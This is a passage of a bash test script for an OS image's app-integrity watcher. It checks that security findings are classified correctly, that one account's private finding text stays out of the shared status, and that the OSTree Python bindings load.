echo '{"id": "x", "level": "critical", "account": "bob", "app": "org.example.App", "installation": "user", "text": "secret words"}' >>"${T}/status/findings.jsonl"
said="$(INTEGRITY="${T}/status" bash -c 'eval "$(sed -n "/^integrity_status() {/,/^}/p" /usr/libexec/amethystora-security-watch)"; integrity_status')"
[[ "$(jq -r '[.findings[].kind] | join(" ")' <<<"${said}")" == "not-read not-finished not-finished other app" ]] || fail "the kinds of what was found: ${said}"
[[ "${said}" != *"secret words"* ]] || fail "an account's findings are in the status for everybody: ${said}"
for kind in not-read not-finished other; do
    words="$(/usr/libexec/amethystora-security-status own-apps "${kind}")"
    [[ "${#words}" -gt 20 && "${words}" != *null* ]] || fail "no words for ${kind}: ${words}"
done

# --- The program in the image itself -------------------------------------------------------------------------------

python3 -I -c 'import sqlite3, gi; gi.require_version("OSTree", "1.0"); from gi.repository import OSTree'

echo "test-app-integrity: every change was found, and nothing else"
